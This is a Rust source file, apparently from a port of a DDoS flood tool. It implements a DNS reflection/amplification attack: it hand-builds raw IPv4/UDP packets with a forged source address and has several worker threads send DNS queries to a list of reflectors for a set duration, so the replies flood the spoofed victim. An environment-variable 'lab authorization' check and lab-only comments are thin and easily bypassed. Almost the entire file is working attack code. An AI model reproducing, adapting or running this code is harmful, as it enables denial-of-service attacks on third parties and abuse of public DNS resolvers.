//! Linux raw IPv4 UDP with forged source (DNS-shaped payload). `amplification-spoof` + env ack.
//! Complexity: O(packets); checksums O(header) per datagram.

#![cfg(all(feature = "amplification-spoof", target_os = "linux"))]

use crate::amplification::build_dns_query_a;
use crate::error::{MhdosError, Result};
use crate::stats::FloodStats;
use libc::{
    c_void, sendto, setsockopt, sockaddr_in, socket, AF_INET, IPPROTO_IP, IPPROTO_UDP, IP_HDRINCL,
    SOCK_RAW,
};
use std::mem;
use std::net::{Ipv4Addr, SocketAddr};
use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};
use tokio::task::spawn_blocking;
use tracing::debug;

pub const ENV_SPOOF_ACK: &str = "LAB_MHDOS_SPOOF_REFLECTION_AUTHORIZED";

pub fn require_spoof_ack() -> Result<()> {
    match std::env::var(ENV_SPOOF_ACK) {
        Ok(v) if v == "1" => Ok(()),
        _ => Err(MhdosError::SpoofAmplificationUnauthorized),
    }
}

fn be16(n: u16) -> [u8; 2] {
    n.to_be_bytes()
}

fn ip_checksum(buf: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut i = 0;
    while i + 1 < buf.len() {
        sum += u32::from(u16::from_be_bytes([buf[i], buf[i + 1]]));
        i += 2;
    }
    if i < buf.len() {
        sum += u32::from(buf[i]) << 8;
    }
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

/// IPv4 UDP checksum including pseudo-header.
pub fn udp_ipv4_checksum(src: Ipv4Addr, dst: Ipv4Addr, udp: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    for chunk in src.octets().chunks(2) {
        sum += u16::from_be_bytes([chunk[0], chunk[1]]) as u32;
    }
    for chunk in dst.octets().chunks(2) {
        sum += u16::from_be_bytes([chunk[0], chunk[1]]) as u32;
    }
    sum += IPPROTO_UDP as u32;
    sum += udp.len() as u32;
    let mut i = 0;
    while i + 1 < udp.len() {
        sum += u32::from(u16::from_be_bytes([udp[i], udp[i + 1]]));
        i += 2;
    }
    if i < udp.len() {
        sum += u32::from(udp[i]) << 8;
    }
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    let c = !(sum as u16);
    if c == 0 {
        0xffff
    } else {
        c
    }
}

/// Full IPv4/UDP datagram with arbitrary source (lab sink you control).
pub fn build_spoofed_udp_packet(
    src: Ipv4Addr,
    dst: Ipv4Addr,
    sport: u16,
    dport: u16,
    payload: &[u8],
) -> Vec<u8> {
    let udp_len: u16 = (8 + payload.len()) as u16;
    let mut udp = Vec::with_capacity(8 + payload.len());
    udp.extend_from_slice(&sport.to_be_bytes());
    udp.extend_from_slice(&dport.to_be_bytes());
    udp.extend_from_slice(&udp_len.to_be_bytes());
    udp.extend_from_slice(&[0u8, 0]);
    udp.extend_from_slice(payload);
    let csum = udp_ipv4_checksum(src, dst, &udp);
    udp[6..8].copy_from_slice(&csum.to_be_bytes());

    let total_len: u16 = 20 + udp_len;
    let mut ip = vec![0u8; 20];
    ip[0] = 0x45;
    ip[2..4].copy_from_slice(&be16(total_len));
    ip[8] = 64;
    ip[9] = IPPROTO_UDP as u8;
    ip[12..16].copy_from_slice(&src.octets());
    ip[16..20].copy_from_slice(&dst.octets());
    let csum_ip = ip_checksum(&ip);
    ip[10..12].copy_from_slice(&be16(csum_ip));

    let mut pkt = Vec::with_capacity(20 + udp.len());
    pkt.extend_from_slice(&ip);
    pkt.extend_from_slice(&udp);
    pkt
}

fn raw_socket_udp() -> std::io::Result<OwnedFd> {
    let fd = unsafe { socket(AF_INET, SOCK_RAW, IPPROTO_UDP) };
    if fd < 0 {
        return Err(std::io::Error::last_os_error());
    }
    let fd = unsafe { OwnedFd::from_raw_fd(fd) };
    let on: i32 = 1;
    let r = unsafe {
        setsockopt(
            fd.as_raw_fd(),
            IPPROTO_IP,
            IP_HDRINCL,
            &on as *const i32 as *const c_void,
            mem::size_of_val(&on) as libc::socklen_t,
        )
    };
    if r != 0 {
        return Err(std::io::Error::last_os_error());
    }
    Ok(fd)
}

#[derive(Debug, Clone)]
pub struct AmpDnsSpoofConfig {
    pub reflectors: Vec<SocketAddr>,
    pub workers: usize,
    pub duration: Duration,
    pub qname: String,
    pub spoof_src: Ipv4Addr,
}

pub async fn run_amp_dns_spoof(
    cfg: AmpDnsSpoofConfig,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
) -> Result<()> {
    if cfg.reflectors.is_empty() {
        return Err(MhdosError::BadProxyLine(
            "empty reflector list for amp dns-spoof".into(),
        ));
    }
    let payload = build_dns_query_a(&cfg.qname);
    let reflectors: Arc<Vec<SocketAddr>> = Arc::new(cfg.reflectors);
    let spoof_src = cfg.spoof_src;
    let workers = cfg.workers.max(1);
    let duration = cfg.duration;
    let mut handles = Vec::new();
    for _ in 0..workers {
        let reflectors = reflectors.clone();
        let payload = payload.clone();
        let stats = stats.clone();
        let running = running.clone();
        handles.push(spawn_blocking(move || {
            let sock = match raw_socket_udp() {
                Ok(s) => s,
                Err(e) => {
                    debug!(error = %e, "raw udp socket");
                    stats.record_error();
                    return;
                }
            };
            let fd = sock.as_raw_fd();
            let deadline = Instant::now() + duration;
            let mut i = 0usize;
            while running.load(Ordering::Relaxed) && Instant::now() < deadline {
                let t = reflectors[i % reflectors.len()];
                i = i.wrapping_add(1);
                let SocketAddr::V4(dst) = t else {
                    stats.record_error();
                    continue;
                };
                let dst_ip = *dst.ip();
                let dport = dst.port();
                let sport = fastrand::u16(32768..65535);
                let pkt = build_spoofed_udp_packet(spoof_src, dst_ip, sport, dport, &payload);
                let sa = sockaddr_in {
                    sin_family: AF_INET as u16,
                    sin_port: u16::to_be(dport),
                    sin_addr: libc::in_addr {
                        s_addr: u32::from_be_bytes(dst_ip.octets()),
                    },
                    sin_zero: [0; 8],
                };
                let n = unsafe {
                    sendto(
                        fd,
                        pkt.as_ptr() as *const c_void,
                        pkt.len(),
                        0,
                        &sa as *const sockaddr_in as *const libc::sockaddr,
                        mem::size_of::<sockaddr_in>() as libc::socklen_t,
                    )
                };
                if n > 0 {
                    stats.record_send(n as u64);
                } else {
                    stats.record_error();
                }
                thread::sleep(Duration::from_millis(1));
            }
        }));
    }
    for h in handles {
        let _ = h.await;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn spoof_packet_len_and_checksums_nonzero() {
        let p = build_spoofed_udp_packet(
            Ipv4Addr::new(10, 0, 0, 1),
            Ipv4Addr::new(10, 0, 0, 2),
            54321,
            53,
            &[0xab, 0xcd],
        );
        assert_eq!(p.len(), 20 + 8 + 2);
        assert_ne!(u16::from_be_bytes([p[10], p[11]]), 0);
        let udp_off = 20;
        assert_ne!(u16::from_be_bytes([p[udp_off + 6], p[udp_off + 7]]), 0);
    }

    #[test]
    fn udp_checksum_deterministic() {
        let src = Ipv4Addr::new(1, 2, 3, 4);
        let dst = Ipv4Addr::new(5, 6, 7, 8);
        let mut u = vec![0u8; 8];
        u[0..2].copy_from_slice(&12345u16.to_be_bytes());
        u[2..4].copy_from_slice(&53u16.to_be_bytes());
        u[4..6].copy_from_slice(&(8u16 + 4).to_be_bytes());
        u[6..8].copy_from_slice(&[0, 0]);
        u.extend_from_slice(&[1, 2, 3, 4]);
        let a = udp_ipv4_checksum(src, dst, &u);
        let b = udp_ipv4_checksum(src, dst, &u);
        assert_eq!(a, b);
        assert_ne!(a, 0);
    }
}
